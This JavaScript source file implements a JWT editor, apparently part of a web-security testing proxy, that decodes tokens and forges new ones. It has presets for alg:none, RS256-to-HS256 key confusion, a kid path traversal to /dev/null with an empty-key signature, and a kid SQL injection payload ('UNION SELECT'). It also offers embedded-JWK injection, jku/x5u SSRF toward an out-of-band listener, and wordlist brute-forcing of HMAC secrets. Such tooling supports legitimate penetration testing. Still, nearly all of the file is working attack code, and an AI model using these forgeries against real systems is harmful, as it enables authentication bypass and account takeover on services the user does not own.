// JWT editor: decode a token's header + payload, edit them, and re-sign — alg:none, key confusion
// (RS→HS, signing HS256 with the server's public key), and weak/known secret. Secret recovery
// (brute force against the built-in list or a wordlist file) runs on the backend. Signing is done
// here with WebCrypto, so nothing leaves the machine.
import { h, toast, debounce, copyText, contextMenu } from './util.js';
import { iconEl, icon } from './icons.js';
import { invoke } from './api.js';
import { pickKey, signWith, publicJwk, keyByKid, loadKeys, deriveDialog, describe } from './jwtkeys.js';

const HS = { HS256: 'SHA-256', HS384: 'SHA-384', HS512: 'SHA-512' };

// token in the message = header.payload.signature, header and payload both base64url-encoded JSON
const JWT_RE = /eyJ[A-Za-z0-9_-]{6,}\.eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*/;
export function findJwt(text) {
  const m = JWT_RE.exec(text || '');
  return m ? m[0] : null;
}

const b64urlToBytes = (s) => {
  s = s.replace(/-/g, '+').replace(/_/g, '/');
  s += '='.repeat((4 - (s.length % 4)) % 4);
  return Uint8Array.from(atob(s), (c) => c.charCodeAt(0));
};
const bytesToB64url = (bytes) => btoa(String.fromCharCode(...bytes)).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
const strToB64url = (s) => bytesToB64url(new TextEncoder().encode(s));
const b64urlToStr = (s) => { try { return new TextDecoder('utf-8', { fatal: false }).decode(b64urlToBytes(s)); } catch { return null; } };

// HMAC implemented on top of crypto.subtle.digest so it also works with a ZERO-LENGTH key
// (WebCrypto's importKey rejects empty HMAC keys — which is exactly the kid→/dev/null attack).
async function hmacDigest(hash, keyBytes, msgBytes) {
  const block = hash === 'SHA-256' ? 64 : 128;
  let k = keyBytes;
  if (k.length > block) k = new Uint8Array(await crypto.subtle.digest(hash, k));
  const key = new Uint8Array(block);
  key.set(k);
  const ipad = new Uint8Array(block);
  const opad = new Uint8Array(block);
  for (let i = 0; i < block; i++) {
    ipad[i] = key[i] ^ 0x36;
    opad[i] = key[i] ^ 0x5c;
  }
  const cat = (a, b) => { const o = new Uint8Array(a.length + b.length); o.set(a); o.set(b, a.length); return o; };
  const inner = new Uint8Array(await crypto.subtle.digest(hash, cat(ipad, msgBytes)));
  return new Uint8Array(await crypto.subtle.digest(hash, cat(opad, inner)));
}

async function hmacSign(alg, secretBytes, signingInput) {
  const sig = await hmacDigest(HS[alg], secretBytes, new TextEncoder().encode(signingInput));
  return bytesToB64url(sig);
}

/**
 * createJwtEditor(token, { onApply, readOnly })
 *  onApply(newToken) — when present, an Apply button writes the forged token back.
 * Returns { el, setToken(token) }.
 */
export function createJwtEditor(token, { onApply = null } = {}) {
  let original = '';
  let newToken = '';
  // the original token's parts, so we can tell if a given secret verifies its signature
  let origSigningInput = '';
  let origSig = '';
  let origAlg = '';
  // set by the kid→/dev/null attack so an empty HMAC key is allowed to sign (the attack itself)
  let emptyKeyAttack = false;
  // signing with a saved key (JWT ▸ Keys): { kid, alg, headerMode: 'update'|'keep', embed }
  let signer = null;
  // after a key is picked, show the header it produces (alg / kid / jwk) in the Header box once
  let syncHeader = false;
  loadKeys();
  const verifyEl = h('span', { class: 'jwt-verify' });

  async function verify() {
    verifyEl.className = 'jwt-verify';
    verifyEl.textContent = '';
    const secret = keyconfCb.checked ? pubKeyTa.value : secretIn.value;
    if (!origSig || !HS[origAlg] || !secret) return;
    try {
      const ok = (await hmacSign(origAlg, new TextEncoder().encode(secret), origSigningInput)) === origSig;
      verifyEl.classList.add(ok ? 'ok' : 'bad');
      verifyEl.textContent = ok ? '✓ signature verifies' : '✗ does not match';
    } catch {
      /* ignore */
    }
  }

  const keyOpt = h('option', { value: 'key', hidden: true }, 'Saved key');
  const algSel = h('select', { class: 'select sm' },
    h('option', { value: 'keep' }, 'Keep algorithm'),
    h('option', { value: 'none' }, 'none (unsigned)'),
    ...Object.keys(HS).map((a) => h('option', { value: a }, a)),
    keyOpt);
  const setSigner = (s) => {
    signer = s;
    syncHeader = !!s;
    keyOpt.hidden = !s;
    if (s) {
      const k = keyByKid(s.kid);
      keyOpt.textContent = `${s.embed ? 'Embedded JWK · ' : ''}${s.alg} · ${k ? describe(k).label : 'key'} ${s.kid.length > 14 ? s.kid.slice(0, 13) + '…' : s.kid}`;
      algSel.value = 'key';
    }
  };
  const headerTa = h('textarea', { class: 'textarea mono jwt-ta', spellcheck: 'false', rows: 4 });
  const payloadTa = h('textarea', { class: 'textarea mono jwt-ta', spellcheck: 'false', rows: 6 });
  const secretIn = h('input', { class: 'input sm mono', spellcheck: 'false', placeholder: 'HMAC secret' });
  const pubKeyTa = h('textarea', { class: 'textarea mono jwt-ta', spellcheck: 'false', rows: 3, placeholder: '-----BEGIN PUBLIC KEY-----\n… the server\'s RSA/EC public key …\n-----END PUBLIC KEY-----' });
  const keyconfCb = h('input', { type: 'checkbox' });
  const keyconfRow = h('label', { class: 'jwt-check' }, keyconfCb, 'Key confusion — sign HS256 with the public key below');
  const keyconfBox = h('div', { class: 'jwt-keyconf', hidden: true }, h('label', { class: 'jwt-label' }, 'Public key (used as the HMAC secret)'), pubKeyTa);
  keyconfCb.addEventListener('change', () => { keyconfBox.hidden = !keyconfCb.checked; if (keyconfCb.checked) { setSigner(null); if (!HS[algSel.value]) algSel.value = 'HS256'; } onChange(); });

  const secretRow = h('div', { class: 'jwt-secret' }, h('label', { class: 'jwt-label' }, 'Secret'), secretIn, verifyEl);
  const errEl = h('div', { class: 'jwt-err' });
  const newTa = h('textarea', { class: 'textarea mono jwt-token', spellcheck: 'false', rows: 3, readOnly: true });
  const copyBtn = h('button', { class: 'btn sm', onclick: () => { copyText(newToken); toast('Token copied', 'ok', 1400); } }, iconEl('copy'), 'Copy');
  const applyBtn = onApply ? h('button', { class: 'btn primary sm', onclick: () => { if (newToken) onApply(newToken); } }, iconEl('check'), 'Replace in request') : null;

  const onChange = debounce(rebuild, 120);
  [headerTa, payloadTa, secretIn, pubKeyTa].forEach((el) => el.addEventListener('input', onChange));
  // typing a real secret leaves the empty-key attack mode; also re-check the original signature
  secretIn.addEventListener('input', () => { emptyKeyAttack = false; verify(); });
  pubKeyTa.addEventListener('input', verify);
  algSel.addEventListener('change', () => {
    if (algSel.value !== 'key') setSigner(null);
    secretRow.hidden = algSel.value === 'none' || algSel.value === 'key' || (algSel.value === 'keep' && !/^HS/.test(curAlg()));
    rebuild();
  });

  function curAlg() {
    try {
      return (JSON.parse(headerTa.value).alg || '').toUpperCase();
    } catch {
      return '';
    }
  }

  async function rebuild() {
    errEl.textContent = '';
    let header;
    let payload;
    try {
      header = JSON.parse(headerTa.value);
    } catch {
      return fail('The header is not valid JSON.');
    }
    try {
      payload = JSON.parse(payloadTa.value);
    } catch {
      return fail('The payload is not valid JSON.');
    }
    const keyconf = keyconfCb.checked;
    // a saved key (Sign… / Embedded JWK)
    if (signer && algSel.value === 'key') {
      const k = keyByKid(signer.kid);
      if (!k) return fail('The signing key was deleted from JWT ▸ Keys.');
      if (signer.embed) {
        header.alg = signer.alg;
        header.kid = k.kid;
        header.jwk = publicJwk(k.jwk);
      } else if (signer.headerMode === 'update') {
        header.alg = signer.alg;
        header.typ = header.typ || 'JWT';
        header.kid = k.kid;
      } else if (signer.headerMode === 'alg') {
        header.alg = signer.alg;
      }
      secretRow.hidden = true;
      if (syncHeader) {
        syncHeader = false;
        headerTa.value = JSON.stringify(header, null, 2);
      }
      const si = `${strToB64url(JSON.stringify(header))}.${strToB64url(JSON.stringify(payload))}`;
      try {
        set(`${si}.${await signWith(k, signer.alg, si)}`);
      } catch (e) {
        fail(`Could not sign with ${signer.alg}: ${e.message || e}`);
      }
      return;
    }
    let alg = algSel.value === 'keep' ? (header.alg || 'HS256') : algSel.value;
    if (keyconf) alg = HS[algSel.value] ? algSel.value : 'HS256';
    header.alg = alg;
    secretRow.hidden = alg === 'none' || keyconf;
    const signingInput = `${strToB64url(JSON.stringify(header))}.${strToB64url(JSON.stringify(payload))}`;
    if (alg === 'none') {
      set(`${signingInput}.`);
    } else if (HS[alg]) {
      const secret = keyconf ? pubKeyTa.value : secretIn.value;
      if (!secret && !emptyKeyAttack) {
        // neutral: waiting for a secret — not an error
        errEl.textContent = '';
        newToken = '';
        newTa.value = '';
        newTa.placeholder = keyconf ? 'Paste the public key to forge the token' : 'Enter the HMAC secret (or pick an attack) to forge the token';
        if (applyBtn) applyBtn.disabled = true;
        return;
      }
      try {
        set(`${signingInput}.${await hmacSign(alg, new TextEncoder().encode(secret), signingInput)}`);
      } catch (e) {
        fail('Could not sign: ' + e);
      }
    } else {
      fail(`Re-signing ${alg} needs its private key: use Sign… with a key from JWT ▸ Keys, or alg:none, key confusion, or a recovered HMAC secret.`);
    }
  }
  function set(t) {
    newToken = t;
    newTa.value = t;
    if (applyBtn) applyBtn.disabled = false;
  }
  function fail(msg) {
    errEl.textContent = msg;
    newToken = '';
    newTa.value = '';
    if (applyBtn) applyBtn.disabled = true;
  }

  async function recover(fromFile) {
    recoverBtn.disabled = true;
    const label = recoverBtn.querySelector('span');
    const old = label.textContent;
    label.textContent = 'Recovering…';
    try {
      let file = null;
      if (fromFile) {
        const info = await invoke('fuzz_pick_file');
        if (!info) return;
        file = info.path;
      }
      const found = await invoke('jwt_crack', { token: original, file });
      if (found != null) {
        secretIn.value = found;
        const a = curAlg();
        algSel.value = HS[a] ? a : 'HS256';
        keyconfCb.checked = false;
        keyconfBox.hidden = true;
        rebuild();
        toast(`Secret recovered: ${found}`, 'ok', 5000);
      } else {
        toast(fromFile ? 'Secret not in that wordlist' : 'Secret not in the common list — try a wordlist', 'warn', 4000);
      }
    } catch (e) {
      toast(String(e), 'error', 6000);
    } finally {
      recoverBtn.disabled = false;
      label.textContent = old;
    }
  }
  const recoverBtn = h('button', { class: 'btn ghost sm', onclick: (e) => { const r = e.currentTarget.getBoundingClientRect(); contextMenu(r.left, r.bottom + 4, [{ label: 'Try common secrets', action: () => recover(false) }, { label: 'From a wordlist file…', action: () => recover(true) }]); } }, iconEl('key'), h('span', {}, 'Recover secret'));

  const quickNone = h('button', { class: 'btn ghost sm', title: 'Forge an unsigned token (CVE-class alg:none bypass)', onclick: () => { algSel.value = 'none'; keyconfCb.checked = false; keyconfBox.hidden = true; rebuild(); } }, 'alg: none');

  // one-click attack presets that forge a token by rewriting the header + signing key
  const setHeader = (fields) => {
    let hdr;
    try {
      hdr = JSON.parse(headerTa.value || '{}');
    } catch {
      hdr = { alg: 'HS256', typ: 'JWT' };
    }
    Object.assign(hdr, fields);
    headerTa.value = JSON.stringify(hdr, null, 2);
  };
  async function applyAttack(kind) {
    if (kind === 'kid-traversal') {
      keyconfCb.checked = false;
      keyconfBox.hidden = true;
      setHeader({ alg: 'HS256', kid: '../../../../../../../../dev/null' });
      algSel.value = 'HS256';
      secretIn.value = '';
      secretRow.hidden = false;
      emptyKeyAttack = true;
      rebuild();
      toast('Forged: kid → /dev/null path traversal, signed with an empty key', 'ok', 5000);
    } else if (kind === 'kid-sqli') {
      emptyKeyAttack = false;
      keyconfCb.checked = false;
      keyconfBox.hidden = true;
      setHeader({ alg: 'HS256', kid: "x' UNION SELECT 'belchykey'-- -" });
      algSel.value = 'HS256';
      secretIn.value = 'belchykey';
      secretRow.hidden = false;
      rebuild();
      toast("Forged: kid SQL injection making the key resolve to 'belchykey'", 'ok', 5000);
    } else if (kind === 'jku' || kind === 'x5u') {
      emptyKeyAttack = false;
      let url;
      try {
        url = await invoke('oob_payload');
      } catch {
        toast('Could not mint an OOB URL (is a project open?)', 'error');
        return;
      }
      setHeader({ [kind]: `${url}/jwks.json` });
      rebuild();
      let running = false;
      try {
        const st = await invoke('oob_status');
        running = !!(st && (st.running || st.listening));
      } catch {
        /* ignore */
      }
      toast(running ? `Set ${kind} to your OOB URL — watch Settings ▸ OOB for the server's callback` : `Set ${kind} to an OOB URL — enable OOB in Settings to observe the callback`, running ? 'ok' : 'warn', 6500);
    }
  }
  // ---- saved keys: Sign…, Embedded JWK, HMAC key confusion, derive the public key
  async function signWithSaved() {
    const r = await pickKey('sign');
    if (!r) return;
    keyconfCb.checked = false;
    keyconfBox.hidden = true;
    emptyKeyAttack = false;
    setSigner({ kid: r.key.kid, alg: r.alg, headerMode: r.headerMode, embed: false });
    rebuild();
  }
  async function embeddedJwk() {
    const r = await pickKey('embed');
    if (!r) return;
    keyconfCb.checked = false;
    keyconfBox.hidden = true;
    emptyKeyAttack = false;
    setSigner({ kid: r.key.kid, alg: r.alg, headerMode: 'update', embed: true });
    rebuild();
    toast('Forged: signed with your key, its public JWK embedded in the header', 'ok', 4500);
  }
  async function keyConfusion() {
    const r = await pickKey('confusion');
    if (!r) return;
    setSigner(null);
    emptyKeyAttack = false;
    keyconfCb.checked = true;
    keyconfBox.hidden = false;
    pubKeyTa.value = r.pem;
    algSel.value = r.alg;
    rebuild();
    verify();
    toast(`Forged: ${r.alg} signed with the public key’s PEM as the HMAC secret`, 'ok', 4500);
  }
  const signBtn = h('button', { class: 'btn sm', title: 'Sign with a key from JWT ▸ Keys (HS / RS / PS / ES / EdDSA)', onclick: signWithSaved }, iconEl('key'), 'Sign…');

  const attacksBtn = h('button', { class: 'btn ghost sm', title: 'Forge an attack token', onclick: (e) => {
    const r = e.currentTarget.getBoundingClientRect();
    contextMenu(r.left, r.bottom + 4, [
      { header: 'With a saved key' },
      { label: 'Embedded JWK…', hint: 'jwk header injection', action: embeddedJwk },
      { label: 'HMAC key confusion…', hint: 'RS → HS with the public key', action: keyConfusion },
      { label: 'Derive the public key from two tokens…', hint: 'rsa_sign2n', action: () => deriveDialog(original, {
        onToken: onApply ? (t) => { onApply(t); toast('Test token put in the request', 'ok', 1800); } : (t) => setToken(t),
        // the lab's last step: sign HS256 with the new symmetric key, only "alg" changes (kid kept)
        onSignWith: async (kid) => {
          await loadKeys();
          keyconfCb.checked = false;
          keyconfBox.hidden = true;
          emptyKeyAttack = false;
          setSigner({ kid, alg: 'HS256', headerMode: 'alg', embed: false });
          rebuild();
          toast('Signed HS256 with the derived key (alg RS256 → HS256)', 'ok', 3500);
        },
      }) },
      { sep: true },
      { header: 'Forge an attack token' },
      { label: 'kid: path traversal → /dev/null', hint: 'empty-key signature', action: () => applyAttack('kid-traversal') },
      { label: 'kid: SQL injection', hint: 'key via UNION SELECT', action: () => applyAttack('kid-sqli') },
      { label: 'jku: SSRF → OOB listener', action: () => applyAttack('jku') },
      { label: 'x5u: SSRF → OOB listener', action: () => applyAttack('x5u') },
    ]);
  } }, iconEl('alert'), h('span', {}, 'More attacks'));

  const el = h('div', { class: 'jwt-editor' },
    h('div', { class: 'jwt-grid' },
      h('div', { class: 'jwt-col' }, h('label', { class: 'jwt-label' }, 'Header'), headerTa, h('label', { class: 'jwt-label' }, 'Payload'), payloadTa),
      h('div', { class: 'jwt-col' },
        h('div', { class: 'jwt-attacks' }, h('span', { class: 'jwt-label' }, 'Attacks'), quickNone, attacksBtn, recoverBtn),
        h('div', { class: 'row', style: { gap: '8px', alignItems: 'center' } }, h('span', { class: 'jwt-label' }, 'Sign as'), algSel, signBtn),
        secretRow,
        keyconfRow, keyconfBox,
        errEl)),
    h('div', { class: 'jwt-out' },
      h('div', { class: 'jwt-out-head' }, h('span', { class: 'jwt-label' }, 'New token'), h('div', { class: 'spacer' }), copyBtn, applyBtn),
      newTa));

  function setToken(tok) {
    original = (tok || '').trim();
    emptyKeyAttack = false;
    setSigner(null);
    const parts = original.split('.');
    const header = parts[0] ? b64urlToStr(parts[0]) : null;
    const payload = parts[1] ? b64urlToStr(parts[1]) : null;
    // remember the original signing input + signature for the verify indicator
    origSigningInput = parts.length >= 2 ? `${parts[0]}.${parts[1]}` : '';
    origSig = parts[2] || '';
    try { origAlg = (JSON.parse(header).alg || '').toUpperCase(); } catch { origAlg = ''; }
    verifyEl.className = 'jwt-verify';
    verifyEl.textContent = '';
    const pretty = (s) => { try { return JSON.stringify(JSON.parse(s), null, 2); } catch { return s; } };
    headerTa.value = header ? pretty(header) : '{"alg":"HS256","typ":"JWT"}';
    payloadTa.value = payload ? pretty(payload) : '{}';
    algSel.value = 'keep';
    keyconfCb.checked = false;
    keyconfBox.hidden = true;
    secretIn.value = '';
    secretRow.hidden = !/^HS/.test(curAlg());
    rebuild();
  }

  setToken(token);
  return { el, setToken };
}
